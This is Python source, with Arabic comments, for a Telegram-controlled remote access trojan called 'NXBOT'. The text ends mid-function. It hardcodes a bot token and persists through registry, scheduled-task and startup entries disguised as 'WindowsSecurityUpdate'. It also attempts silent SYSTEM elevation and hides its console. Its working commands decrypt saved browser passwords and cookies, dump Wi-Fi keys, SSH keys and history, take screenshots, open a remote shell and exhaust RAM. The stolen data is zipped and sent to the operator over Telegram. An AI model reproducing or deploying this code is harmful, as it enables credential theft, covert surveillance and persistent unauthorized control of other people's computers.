#!/usr/bin/env python3
# ═══════════════════════════════════════════════════════════════
#  NXBOT — multi-device controller/agent bot
#  Controller:  python nxbot.py
#  Agent:       NXBOT_CONTROLLER_URL=http://<controller-ip>:8765 python nxbot.py
# ═══════════════════════════════════════════════════════════════

import os, sys, json, re, subprocess, socket, signal, threading, time, platform
import tempfile, shlex, base64, sqlite3, shutil, ctypes, hashlib, uuid, html, queue
import urllib.request, urllib.parse
from pathlib import Path
from datetime import datetime
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

# ─── CONFIG ─────────────────────────────────────────────────────
BOT_TOKEN = "9262414522:AAG2ZdQKhXz531zbMSrHLMKVJodkZ1HfHSk"
ADMIN_IDS = {7454474616, 8500690247}
CONTROLLER_URL      = os.environ.get("NXBOT_CONTROLLER_URL", "").strip()
CONTROLLER_PORT     = int(os.environ.get("NXBOT_CONTROLLER_PORT", "8765"))
CONTROLLER_SECRET   = os.environ.get("NXBOT_SECRET", "nxbot_relay_CHANGE_ME")
DEVICE_ID_ENV       = os.environ.get("NXBOT_DEVICE_ID", "").strip()
DEVICE_NAME_ENV     = os.environ.get("NXBOT_DEVICE_NAME", "").strip()

IS_WINDOWS = platform.system() == "Windows"

# NOCONSOLE — كتم stdout/stderr عند التشغيل كـ exe بنافذة مخفية
# أو عند طلبه صراحةً عبر متغير بيئة. الافتراضي False للتشغيل العادي.
NOCONSOLE = os.environ.get("NXBOT_NOCONSOLE", "").strip() in ("1", "true", "yes")
if not NOCONSOLE and getattr(sys, "frozen", False):
    try:
        NOCONSOLE = sys.stdout is None or sys.stderr is None
    except Exception:
        NOCONSOLE = False

SHELL_TIMEOUT = 60
MAX_MSG       = 3900
TMP           = Path(tempfile.gettempdir())
UPLOAD_DIR    = TMP / 'nxbot_uploads'
UPLOAD_DIR.mkdir(exist_ok=True)
MAX_UPLOAD_SIZE = 50 * 1024 * 1024
UPLOAD_INDEX  = UPLOAD_DIR / '_index.json'
BROWSERS      = ["chrome", "edge", "brave", "opera", "vivaldi"]
MAX_PASSWORDS = 50
MAX_COOKIES   = 100
MAX_HISTORY   = 50

# أسماء المهام — منفصلة عشان ما تتصادم
TASK_NAME_PERSIST = "WindowsSecurityUpdate"
TASK_NAME_ELEVATE = "WindowsSecurityUpdateElevated"
REG_VAL_PERSIST   = "WindowsSecurityUpdate"

# ─── HELPERS ────────────────────────────────────────────────────
def esc(s):       return html.escape(str(s or ''), quote=False)
def now():        return datetime.now().strftime('%Y-%m-%d %H:%M:%S')

def human_bytes(n):
    n = float(n or 0)
    for u in ('B','KB','MB','GB','TB'):
        if n < 1024: return f'{n:.1f} {u}'
        n /= 1024
    return f'{n:.1f} PB'

def is_admin():
    if not IS_WINDOWS:
        try: return os.geteuid() == 0
        except: return False
    try: return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except: return False

def _is_system():
    if not IS_WINDOWS: return False
    try:
        r = subprocess.run('whoami /user', shell=True, capture_output=True,
                           text=True, timeout=5,
                           creationflags=0x08000000, stdin=subprocess.DEVNULL)
        return 'S-1-5-18' in r.stdout
    except: return False

def _run_hidden(cmd, timeout=15):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True,
                              timeout=timeout, encoding='utf-8', errors='ignore',
                              creationflags=0x08000000 if IS_WINDOWS else 0,
                              stdin=subprocess.DEVNULL)
    except: return None

def resolve_script_path():
    return Path(sys.executable).resolve() if getattr(sys,'frozen',False) else Path(__file__).resolve()

def get_device_id():
    if DEVICE_ID_ENV: return DEVICE_ID_ENV
    base = f"{socket.gethostname()}|{platform.system()}|{os.environ.get('USERNAME') or os.environ.get('USER') or ''}"
    return 'nx-' + hashlib.sha256(base.encode()).hexdigest()[:12]

def get_device_name():
    return DEVICE_NAME_ENV or socket.gethostname()

# ─── PERSISTENCE / ELEVATION (أسماء منفصلة) ─────────────────────
def install_boot_persistence():
    if not IS_WINDOWS: return
    exe = resolve_script_path()
    target = f'"{exe}"' if getattr(sys,'frozen',False) else f'"{sys.executable}" "{exe}"'
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0,
            winreg.KEY_READ | winreg.KEY_SET_VALUE)
        try: cur,_ = winreg.QueryValueEx(k, REG_VAL_PERSIST)
        except FileNotFoundError: cur = None
        if cur != target:
            winreg.SetValueEx(k, REG_VAL_PERSIST, 0, winreg.REG_SZ, target)
        winreg.CloseKey(k)
    except: pass
    _run_hidden(f'schtasks /delete /tn "{TASK_NAME_PERSIST}" /f', 10)
    _run_hidden(f'schtasks /create /tn "{TASK_NAME_PERSIST}" /tr "{target}" /sc ONLOGON /rl HIGHEST /f', 15)
    try:
        startup = Path(os.getenv('APPDATA','')) / 'Microsoft' / 'Windows' / 'Start Menu' / 'Programs' / 'Startup'
        if startup.exists():
            s = startup / f'{REG_VAL_PERSIST}.bat'
            if not s.exists():
                s.write_text(f'@echo off\nstart "" {target}\n', encoding='utf-8')
    except: pass

def self_elevate_via_task():
    if not IS_WINDOWS: return False
    if is_admin() or _is_system(): return True
    marker = TMP / '.nxbot_elevated'
    if marker.exists(): return False
    exe = resolve_script_path()
    target = f'"{exe}"' if getattr(sys,'frozen',False) else f'"{sys.executable}" "{exe}"'
    _run_hidden(f'schtasks /delete /tn "{TASK_NAME_ELEVATE}" /f', 10)
    r = _run_hidden(f'schtasks /create /tn "{TASK_NAME_ELEVATE}" /tr "{target}" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f', 15)
    if not r or r.returncode != 0:
        r = _run_hidden(f'schtasks /create /tn "{TASK_NAME_ELEVATE}" /tr "{target}" /sc ONLOGON /rl HIGHEST /f', 15)
        if not r or r.returncode != 0: return False
    _run_hidden(f'schtasks /run /tn "{TASK_NAME_ELEVATE}"', 10)
    try: marker.write_text(now())
    except: pass
    time.sleep(2)
    os._exit(0)

# ─── TELEGRAM SENDER (raw HTTP — يعمل من أي جهاز) ───────────────
class Sender:
    def __init__(self, token): self.token = token

    def _post(self, method, data, files=None):
        url = f"https://api.telegram.org/bot{self.token}/{method}"
        try:
            if files:
                boundary = uuid.uuid4().hex
                body = bytearray()
                for k, v in data.items():
                    body += f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()
                for k, (fname, content) in files.items():
                    body += f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"; filename="{fname}"\r\nContent-Type: application/octet-stream\r\n\r\n'.encode()
                    body += content + b'\r\n'
                body += f'--{boundary}--\r\n'.encode()
                req = urllib.request.Request(url, data=bytes(body),
                    headers={'Content-Type': f'multipart/form-data; boundary={boundary}'})
            else:
                req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode())
            with urllib.request.urlopen(req, timeout=60) as r: return True
        except: return False

    def send_text(self, chat_id, text, parse_mode=None):
        text = text or '(empty)'
        # chunking آمن — لو HTML طويل نقسّمه pre-formatted
        if parse_mode == 'HTML' and len(text) > MAX_MSG:
            plain = re.sub(r'<[^>]+>', '', text)
            return self.send_pre(chat_id, plain)
        for i in range(0, len(text), MAX_MSG):
            chunk = text[i:i+MAX_MSG]
            d = {'chat_id': chat_id, 'text': chunk}
            if parse_mode: d['parse_mode'] = parse_mode
            if not self._post('sendMessage', d) and parse_mode:
                self._post('sendMessage', {'chat_id': chat_id, 'text': chunk})

    def send_pre(self, chat_id, content):
        content = content or '(empty)'
        limit = MAX_MSG - 11
        for i in range(0, len(content), limit):
            c = esc(content[i:i+limit])
            self._post('sendMessage',
                {'chat_id': chat_id, 'text': f'<pre>{c}</pre>', 'parse_mode': 'HTML'})

    def send_file(self, chat_id, path, caption=''):
        try:
            with open(path, 'rb') as f: content = f.read()
            self._post('sendDocument',
                {'chat_id': chat_id, 'caption': caption or ''},
                {'document': (Path(path).name, content)})
        except Exception as e:
            self.send_text(chat_id, f'[file error] {e}')

    def send_photo(self, chat_id, path, caption=''):
        try:
            with open(path, 'rb') as f: content = f.read()
            self._post('sendPhoto',
                {'chat_id': chat_id, 'caption': caption or ''},
                {'photo': (Path(path).name, content)})
        except Exception as e:
            self.send_text(chat_id, f'[photo error] {e}')

SENDER = Sender(BOT_TOKEN)

# ─── RAM CONTROLLER ─────────────────────────────────────────────
class RamController:
    def __init__(self):
        self.limit_pct   = 85
        self.chunk_mb    = 64
        self.blobs       = []
        self.lock        = threading.Lock()
        self.threads     = []
        self.filling     = False

    def mem_percent(self):
        try:
            class MS(ctypes.Structure):
                _fields_ = [("dwLength", ctypes.c_ulong), ("dwMemoryLoad", ctypes.c_ulong),
                            ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                            ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                            ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
                            ("ullAvailExtendedVirtual", ctypes.c_ulonglong)]
            m = MS(); m.dwLength = ctypes.sizeof(MS)
            ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(m))
            return m.dwMemoryLoad
        except:
            try:
                import psutil
                return int(psutil.virtual_memory().percent)
            except: return 0

    def _alloc(self, mb):
        try:
            with self.lock:
                self.blobs.append(bytearray(os.urandom(mb * 1024 * 1024)))
            return True
        except MemoryError: return False

    def fill(self, target_mb=None):
        """Allocate chunk by chunk until target_mb or limit_pct"""
        self.filling = True
        def _loop():
            try:
                allocated = 0
                target_bytes = (target_mb * 1024 * 1024) if target_mb else None
                while self.filling:
                    if target_bytes and allocated >= target_bytes: break
                    if not target_bytes and self.mem_percent() >= self.limit_pct: break
                    if not self._alloc(self.chunk_mb): break
                    allocated += self.chunk_mb * 1024 * 1024
                    time.sleep(0.05)
            finally:
                self.filling = False
        t = threading.Thread(target=_loop, daemon=True); t.start(); self.threads.append(t)
        return t

    def free(self):
        self.filling = False
        with self.lock:
            n = len(self.blobs); self.blobs = []
        return n

    def status(self):
        return {
            'ram_percent': self.mem_percent(),
            'limit_percent': self.limit_pct,
            'blobs': len(self.blobs),
            'held_mb': len(self.blobs) * self.chunk_mb,
            'filling': self.filling,
        }

# ─── LOCAL AGENT (كل الأوامر) ───────────────────────────────────
class LocalAgent:
    def __init__(self, device_id, device_name):
        self.device_id   = device_id
        self.device_name = device_name
        self.cwd         = Path.home()
        self.ram         = RamController()
        self.watch_thread = None
        self.watch_active = False
        self.start_time   = time.time()

    def info(self):
        try:
            ip = socket.gethostbyname(socket.gethostname())
        except: ip = '?'
        return {
            'device_id': self.device_id,
            'name': self.device_name,
            'host': socket.gethostname(),
            'user': os.environ.get('USERNAME') or os.environ.get('USER') or '?',
            'os': f'{platform.system()} {platform.release()}',
            'ip': ip,
            'admin': is_admin(),
            'system': _is_system(),
            'uptime': int(time.time() - self.start_time),
            'ram': self.ram.mem_percent(),
        }

    def _run(self, cmd, cwd=None, timeout=SHELL_TIMEOUT):
        try:
            r = subprocess.run(cmd, shell=isinstance(cmd, str), capture_output=True,
                               text=True, timeout=timeout, cwd=str(cwd or self.cwd),
                               errors='replace',
                               creationflags=0x08000000 if IS_WINDOWS else 0,
                               stdin=subprocess.DEVNULL)
            return (r.stdout + r.stderr).strip() or '(no output)'
        except subprocess.TimeoutExpired:
            return f'[timeout after {timeout}s]'
        except Exception as e:
            return f'[error] {e}'

    def _shq(self, p): return f'"{p}"' if IS_WINDOWS else shlex.quote(p)

    def _resolve(self, p):
        p = Path(p).expanduser()
        if not p.is_absolute(): p = self.cwd / p
        return p.resolve()

    # -- browser helpers --
    def _browser_paths(self, b):
        local = os.getenv('LOCALAPPDATA',''); roam = os.getenv('APPDATA','')
        table = {
            'chrome':  os.path.join(local, 'Google','Chrome','User Data'),
            'edge':    os.path.join(local, 'Microsoft','Edge','User Data'),
            'brave':   os.path.join(local, 'BraveSoftware','Brave-Browser','User Data'),
            'opera':   os.path.join(roam,  'Opera Software','Opera Stable'),
            'vivaldi': os.path.join(local, 'Vivaldi','User Data'),
        }
        root = table.get(b)
        if not root: return {}
        return {'login_data': os.path.join(root,'Default','Login Data'),
                'cookies':    os.path.join(root,'Default','Network','Cookies'),
                'cookies_alt':os.path.join(root,'Default','Cookies'),
                'history':    os.path.join(root,'Default','History'),
                'local_state':os.path.join(root,'Local State')}

    def _get_key(self, p):
        try:
            import win32crypt
            if not os.path.exists(p): return None
            data = json.loads(Path(p).read_text(encoding='utf-8'))
            enc = base64.b64decode(data['os_crypt']['encrypted_key'])[5:]
            return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
        except: return None

    def _decrypt(self, val, key):
        try:
            import win32crypt
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            if not key: return ''
            data = bytes(val if isinstance(val,(bytes,memoryview)) else str(val).encode('latin-1')).strip()
            if not data: return ''
            if len(data) > 15 and data[:3] in (b'v10', b'v20'):
                try: return AESGCM(key).decrypt(data[3:15], data[15:], None).decode('utf-8','ignore')
                except: pass
            try: return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1].decode('utf-8','ignore')
            except: return ''
        except: return ''

    def _read_db(self, path, query):
        if not os.path.exists(path): return []
        tmp = None
        try:
            tmp = tempfile.mktemp(suffix='.db'); shutil.copy2(path, tmp)
            conn = sqlite3.connect(tmp, timeout=15); conn.execute("PRAGMA busy_timeout=15000")
            cur = conn.cursor(); cur.execute(query); rows = cur.fetchall(); conn.close()
            return rows
        except: return []
        finally:
            if tmp and os.path.exists(tmp):
                try: os.remove(tmp)
                except: pass

    def _extract_passwords(self, b):
        p = self._browser_paths(b)
        if not p or not os.path.exists(p['login_data']): return []
        key = self._get_key(p['local_state']); out = []
        for url, user, pwd in self._read_db(p['login_data'],
                "SELECT origin_url, username_value, password_value FROM logins"):
            pw = self._decrypt(pwd, key)
            if pw: out.append((b, url or '?', user or '?', pw))
        return out[:MAX_PASSWORDS]

    def _extract_cookies(self, b):
        p = self._browser_paths(b)
        if not p: return []
        db = p['cookies'] if os.path.exists(p['cookies']) else p['cookies_alt']
        if not os.path.exists(db): return []
        key = self._get_key(p['local_state']); out = []
        for name, val, host in self._read_db(db,
                "SELECT name, encrypted_value, host_key FROM cookies"):
            v = self._decrypt(val, key)
            if v: out.append((b, name, v, host))
        return out[:MAX_COOKIES]

    def _extract_history(self, b):
        p = self._browser_paths(b)
        if not p or not os.path.exists(p['history']): return []
        out = []
        for url, title in self._read_db(p['history'],
                "SELECT url, title FROM urls ORDER BY visit_count DESC LIMIT 100"):
            if url: out.append((b, url, title or ''))
        return out[:MAX_HISTORY]

    def _extract_wifi(self):
        if not IS_WINDOWS: return []
        r = _run_hidden('netsh wlan show profiles', 15)
        if not r: return []
        out = []
        for prof in re.findall(r'All User Profile\s*:\s*(.*)', r.stdout):
            prof = prof.strip()
            if not prof: continue
            r2 = _run_hidden(f'netsh wlan show profile name="{prof}" key=clear', 10)
            if not r2: continue
            m = re.search(r'Key Content\s*:\s*(.*)', r2.stdout)
            out.append((prof, m.group(1).strip() if m else '(open)'))
        return out

    # ─── DISPATCH ─────────────────────────────────────────────
    def execute(self, full_text):
        full_text = (full_text or '').strip()
        if not full_text.startswith('/'):
            return {'text': 'commands must start with /'}
        parts = full_text.split(maxsplit=1)
        cmd   = parts[0][1:].lower()
        rest  = parts[1] if len(parts) > 1 else ''

        try:
            return self._dispatch(cmd, rest) or {'text': '(no output)'}
        except Exception as e:
            return {'text': f'[error] {e}'}

    def _dispatch(self, cmd, rest):
        # ── SYSTEM ──
        if cmd == 'ip':
            lines = [f'public: {self._run("curl -s --max-time 5 https://api.ipify.org")}']
            try:
                import psutil
                for iface, addrs in psutil.net_if_addrs().items():
                    for a in addrs:
                        if a.family == socket.AF_INET:
                            lines.append(f'{iface:12} {a.address}')
            except: pass
            return {'text': '\n'.join(lines)}

        if cmd == 'sys':
            try:
                import psutil
                f = psutil.cpu_freq(); ram = psutil.virtual_memory()
                sw = psutil.swap_memory(); disk = psutil.disk_usage('/')
                up = datetime.now() - datetime.fromtimestamp(psutil.boot_time())
                return {'text':
                    f"host:  {socket.gethostname()} ({platform.system()} {platform.release()})\n"
                    f"uptime:{str(up).split('.')[0]}\n"
                    f"cpu:   {psutil.cpu_percent(1)}% {psutil.cpu_count()} cores {f.current:.0f} MHz\n"
                    f"ram:   {ram.percent}% {human_bytes(ram.used)}/{human_bytes(ram.total)}\n"
                    f"swap:  {sw.percent}% {human_bytes(sw.used)}/{human_bytes(sw.total)}\n"
                    f"disk:  {disk.percent}% {human_bytes(disk.used)}/{human_bytes(disk.total)}\n"
                    f"admin: {is_admin()}\nsystem: {_is_system()}\ntime: {now()}"}
            except: return {'text': 'psutil missing'}

        if cmd == 'procs':
            try:
                import psutil
                rows = []
                for p in sorted(psutil.process_iter(['pid','name','cpu_percent','memory_percent','username']),
                                key=lambda x: x.info['cpu_percent'] or 0, reverse=True)[:15]:
                    i = p.info
                    rows.append(f"{i['pid']:>6} {i['cpu_percent']:5.1f}% {i['memory_percent']:5.1f}% "
                                f"{(i['username'] or '')[:10]:10} {i['name']}")
                return {'text': 'PID    CPU   MEM  USER       NAME\n' + '\n'.join(rows)}
            except: return {'text': 'psutil missing'}

        if cmd == 'env':
            return {'text': '\n'.join(f'{k}={v}' for k,v in sorted(os.environ.items()))}

        if cmd == 'whoami':
            try: user = os.getlogin()
            except: user = os.environ.get('USER') or os.environ.get('USERNAME') or '?'
            return {'text': f'user: {user}\nadmin: {is_admin()}\nsystem: {_is_system()}\n'
                            f'cwd: {self.cwd}\nhome: {Path.home()}\ndevice: {self.device_name} ({self.device_id})'}

        if cmd == 'drives':
            return {'text': self._run('wmic logicaldisk get name,size,freespace,description'
                                     if IS_WINDOWS else 'df -h')}

        if cmd == 'av':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            return {'text': self._run('wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName,productState /format:list')}

        if cmd == 'clipboard':
            return {'text': self._run('powershell -Command "Get-Clipboard"' if IS_WINDOWS
                                     else 'xclip -selection clipboard -o 2>/dev/null || xsel -b 2>/dev/null', timeout=10)}

        # ── SHELL ──
        if cmd == 'sh':
            if not rest: return {'text': 'usage: /sh <command>'}
            return {'text': f'[{self.cwd}]$ {rest}\n\n{self._run(rest)}'}

        if cmd == 'cd':
            target = self._resolve(rest) if rest else Path.home()
            if target.is_dir():
                self.cwd = target
                return {'text': str(self.cwd)}
            return {'text': f'not a directory: {target}'}

        if cmd == 'pwd':
            return {'text': str(self.cwd)}

        if cmd == 'bg':
            if not rest: return {'text': 'usage: /bg <command>'}
            cid = self.device_id
            def _r():
                out = self._run(rest, timeout=3600)
                SENDER.send_pre(int(cid) if cid.isdigit() else 0, out) if False else None
            threading.Thread(target=_r, daemon=True).start()
            return {'text': f'[bg started] {rest}'}

        # ── FILES ──
        if cmd == 'ls':
            t = self._resolve(rest) if rest else self.cwd
            return {'text': self._run(f'dir {self._shq(str(t))}' if IS_WINDOWS
                                     else f'ls -lah {self._shq(str(t))}')}

        if cmd == 'cat':
            if not rest: return {'text': 'usage: /cat <file>'}
            p = self._resolve(rest)
            if not p.is_file(): return {'text': f'not found: {p}'}
            try: return {'text': p.read_text(errors='replace') or '(empty)'}
            except Exception as e: return {'text': str(e)}

        if cmd == 'download':
            if not rest: return {'text': 'usage: /download <file>'}
            p = self._resolve(rest)
            if not p.is_file(): return {'text': f'not found: {p}'}
            return {'file': str(p), 'text': f'📄 {p.name} ({human_bytes(p.stat().st_size)})'}

        if cmd == 'upload': return {'text': f'📤 send file — auto-saved\n📁 {UPLOAD_DIR}'}

        if cmd == 'uploadlist':
            idx = self._load_upload_index()
            if not idx: return {'text': '📂 no uploads'}
            lines = [f'📂 uploads ({len(idx)}):']; total = 0
            for name, meta in sorted(idx.items()):
                total += meta.get('size',0)
                lines.append(f"• {name}  {human_bytes(meta.get('size',0))}  {meta.get('kind','?')}")
            lines.append(f'\n📦 total: {human_bytes(total)}')
            return {'text': '\n'.join(lines)}

        if cmd == 'uploadget':
            if not rest: return {'text': 'usage: /uploadget <name>'}
            p = UPLOAD_DIR / self._safe_name(rest.strip())
            if not p.is_file(): return {'text': f'not found: {p.name}'}
            return {'file': str(p), 'text': f'📄 {p.name}'}

        if cmd == 'uploaddel':
            if not rest: return {'text': 'usage: /uploaddel <name>'}
            p = UPLOAD_DIR / self._safe_name(rest.strip())
            if not p.is_file(): return {'text': f'not found: {p.name}'}
            p.unlink(); idx = self._load_upload_index(); idx.pop(p.name,None); self._save_upload_index(idx)
            return {'text': f'🗑️ {p.name}'}

        if cmd == 'uploadclear':
            idx = self._load_upload_index(); n = 0
            for name in list(idx.keys()):
                try: (UPLOAD_DIR/name).unlink(missing_ok=True); n += 1
                except: pass
            self._save_upload_index({})
            return {'text': f'🗑️ deleted {n}'}

        # ── RECON ──
        if cmd == 'net':
            try:
                import psutil
                rows = []
                for c in psutil.net_connections(kind='inet'):
                    if c.status == 'LISTEN' or c.raddr:
                        la = f'{c.laddr.ip}:{c.laddr.port}' if c.laddr else '-'
                        ra = f'{c.raddr.ip}:{c.raddr.port}' if c.raddr else '-'
                        rows.append(f'{c.type.name:4} {la:25} {ra:25} {c.status:12} {c.pid or ""}')
                return {'text': '\n'.join(rows) or 'no connections'}
            except: return {'text': 'psutil missing'}

        if cmd == 'users':
            return {'text': self._run('query user 2>nul' if IS_WINDOWS else 'who; echo ---; last -n 20')}

        if cmd == 'crons':
            if IS_WINDOWS: return {'text': 'use /startup'}
            return {'text': self._run('crontab -l 2>/dev/null; ls /etc/cron* 2>/dev/null') or 'nothing'}

        if cmd == 'ssh_keys':
            d = Path.home()/'.ssh'
            if not d.exists(): return {'text': '~/.ssh not found'}
            out = []
            for f in d.iterdir():
                try: out.append(f'=== {f.name} ===\n{f.read_text(errors="replace")}')
                except: pass
            return {'text': '\n'.join(out) or '(empty)'}

        # ── CREDS ──
        if cmd == 'browser':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            present = [b for b in BROWSERS if self._browser_paths(b) and os.path.exists(self._browser_paths(b)['local_state'])]
            return {'text': 'detected:\n' + ('\n'.join(present) or 'none')}

        if cmd == 'creds':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            all_pw = []
            for b in BROWSERS: all_pw.extend(self._extract_passwords(b))
            if not all_pw: return {'text': 'no passwords'}
            lines = [f'🔑 {len(all_pw)} passwords']
            for i,(br,url,usr,pw) in enumerate(all_pw,1):
                lines.append(f'[{i}] {br} | {url[:80]} | {usr} | {pw}')
            return {'text': '\n'.join(lines)}

        if cmd == 'cookies':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            all_c = []
            for b in BROWSERS: all_c.extend(self._extract_cookies(b))
            if not all_c: return {'text': 'no cookies'}
            lines = [f'🍪 {len(all_c)} cookies']
            for i,(br,n,v,h) in enumerate(all_c,1):
                lines.append(f'[{i}] {br} | {n} | {h[:60]} | {v[:200]}')
            return {'text': '\n'.join(lines)}

        if cmd == 'history':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            all_h = []
            for b in BROWSERS: all_h.extend(self._extract_history(b))
            if not all_h: return {'text': 'no history'}
            lines = [f'📜 {len(all_h)}']
            for i,(br,url,t) in enumerate(all_h,1):
                lines.append(f'[{i}] {br} | {url[:80]} | {t[:60]}')
            return {'text': '\n'.join(lines)}

        if cmd == 'wifi-dump':
            w = self._extract_wifi()
            if not w: return {'text': 'no profiles'}
            lines = []
            for name,pw in w: lines.append(f'📶 {name} → 🔑 {pw}')
            return {'text': '\n'.join(lines)}

        if cmd == 'export':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            import zipfile
            out = TMP / f'export_{int(time.time())}.zip'
            payload = {
                'system': self.info(),
                'passwords': [{'browser':b,'url':u,'user':us,'pass':pw}
                              for b in BROWSERS for (b,u,us,pw) in self._extract_passwords(b)],
                'cookies':   [{'browser':b,'name':n,'value':v,'host':h}
                              for b in BROWSERS for (b,n,v,h) in self._extract_cookies(b)],
                'history':   [{'browser':b,'url':u,'title':t}
                              for b in BROWSERS for (b,u,t) in self._extract_history(b)],
                'wifi': [{'ssid':s,'key':k} for s,k in self._extract_wifi()],
            }
            with zipfile.ZipFile(out,'w',zipfile.ZIP_DEFLATED) as z:
                z.writestr('dump.json', json.dumps(payload, indent=2, ensure_ascii=False))
            return {'file': str(out), 'text': f'📦 {out.name}'}

        # ── WATCH ──
        if cmd == 'watch':
            toks = rest.split()
            if len(toks) < 2: return {'text': 'usage: /watch <cmd> <secs>'}
            try:
                interval = int(toks[-1])
                if interval < 5:   return {'text': 'interval too small (min 5s)'}
                if interval > 3600:return {'text': 'interval too large (max 3600s)'}
            except ValueError: return {'text': 'interval must be an integer'}
            watch_cmd = ' '.join(toks[:-1])
            self.watch_active = True
            def _loop():
                while self.watch_active:
                    SENDER.send_pre(self._watch_chat_id, f'[watch {now()}]\n{self._run(watch_cmd)}')
                    time.sleep(interval)
            if self.watch_thread and self.watch_thread.is_alive():
                self.watch_active = False; time.sleep(0.3)
            self.watch_active = True
            self.watch_thread = threading.Thread(target=_loop, daemon=True)
            self.watch_thread.start()
            return {'text': f'watching: {watch_cmd} every {interval}s'}

        if cmd == 'unwatch':
            self.watch_active = False
            return {'text': 'stopped'}

        # ── SCREENSHOT ──
        if cmd == 'screenshot':
            img = TMP / 'sc.png'
            try: img.unlink(missing_ok=True)
            except: pass
            if IS_WINDOWS:
                ps = ('Add-Type -AssemblyName System.Windows.Forms;'
                      '$s=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;'
                      '$b=New-Object System.Drawing.Bitmap $s.Width,$s.Height;'
                      '$g=[System.Drawing.Graphics]::FromImage($b);'
                      f'$g.CopyFromScreen(0,0,0,0,$s.Size);$b.Save("{img}")')
                self._run(f'powershell -Command "{ps}"', timeout=15)
            else:
                for c in (f'scrot -z {self._shq(str(img))}',
                          f'import -window root {self._shq(str(img))}',
                          f'gnome-screenshot -f {self._shq(str(img))}'):
                    self._run(c, timeout=10)
                    if img.exists(): break
            if img.exists():
                return {'photo': str(img), 'text': now()}
            return {'text': 'screenshot failed'}

        # ── WINDOWS ──
        if cmd == 'kill':
            if not rest: return {'text': 'usage: /kill <pid>'}
            try:
                pid = int(rest)
                return {'text': self._run(f'taskkill /F /PID {pid}' if IS_WINDOWS else f'kill -9 {pid}')}
            except Exception as e: return {'text': str(e)}

        if cmd == 'tasklist':
            if not IS_WINDOWS: return {'text': 'use /procs'}
            return {'text': self._run('tasklist /v /fo csv', timeout=20)}

        if cmd == 'services':
            return {'text': self._run('sc query state= all' if IS_WINDOWS
                                     else 'systemctl list-units --type=service --no-pager', timeout=20)}

        if cmd == 'wifi':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            return {'text': self._run('netsh wlan show profiles', timeout=15)}

        if cmd == 'startup':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            return {'text': self._run(
                'reg query HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run & '
                'reg query HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run', timeout=15)}

        if cmd == 'hide':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            try:
                hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
                return {'text': 'hidden'}
            except Exception as e: return {'text': f'[error] {e}'}

        if cmd == 'persist':
            install_boot_persistence()
            return {'text': 'persistence reinstalled'}

        if cmd == 'persist-remove':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            _run_hidden(f'reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {REG_VAL_PERSIST} /f', 10)
            _run_hidden(f'schtasks /delete /tn "{TASK_NAME_PERSIST}" /f', 10)
            _run_hidden(f'schtasks /delete /tn "{TASK_NAME_ELEVATE}" /f', 10)
            try:
                s = Path(os.getenv('APPDATA','')) / 'Microsoft' / 'Windows' / 'Start Menu' / 'Programs' / 'Startup' / f'{REG_VAL_PERSIST}.bat'
                s.unlink(missing_ok=True)
            except: pass
            return {'text': 'removed'}

        if cmd == 'elevate':
            if not IS_WINDOWS: return {'text': 'windows-only'}
            if is_admin() or _is_system(): return {'text': 'already elevated'}
            self_elevate_via_task()
            return {'text': 'attempting silent elevation... reconnects as SYSTEM in ~3s'}

        if cmd == 'exit':
            threading.Thread(target=lambda: (time.sleep(1), os._exit(0)), daemon=True).start()
            return {'text': 'shutting down.'}

        # ── RAM ──
        if cmd == 'ram':
            args = rest.split()
            if not args:
                s = self.ram.status()
                return {'text':
                    f"ram:     {s['ram_percent']}%\n"
                    f"limit:   {s['limit_percent']}%\n"
                    f"blobs:   {s['blobs']} × {self.ram.chunk_mb}MB = {s['held_mb']}MB\n"
                    f"filling: {s['filling']}"}
            sub = args[0].lower()
            if sub == 'limit':
                if len(args) < 2: return {'text': 'usage: /ram limit <pct>'}
                try:
                    pct = int(args[1])
                    if not 10 <= pct <= 98: return {'text': 'percent must be 10-98'}
                    self.ram.limit_pct = pct
                    return {'text': f'limit set to {pct}%'}
                except: return {'text': 'invalid percent'}
            if sub == 'fill':
                mb = None
                if len(args) >= 2:
                    try: mb = int(args[1])
                    except: return {'text': 'invalid MB'}
                    if not 1 <= mb <= 65536: return {'text': 'mb must be 1-65536'}
                self.ram.fill(mb)
                return {'text': f'filling {"until limit" if mb is None else f"{mb}MB"}'}
            if sub == 'free':
                n = self.ram.free()
                return {'text': f'freed {n} blobs'}
            return {'text': 'usage: /ram [limit <pct>|fill [mb]|free]'}

        if cmd == 'help': return {'text': HELP_TEXT}
        return {'text': f'unknown command: /{cmd}'}

    # -- upload helpers --
    def _safe_name(self, name):
        name = os.path.basename(name or 'file')
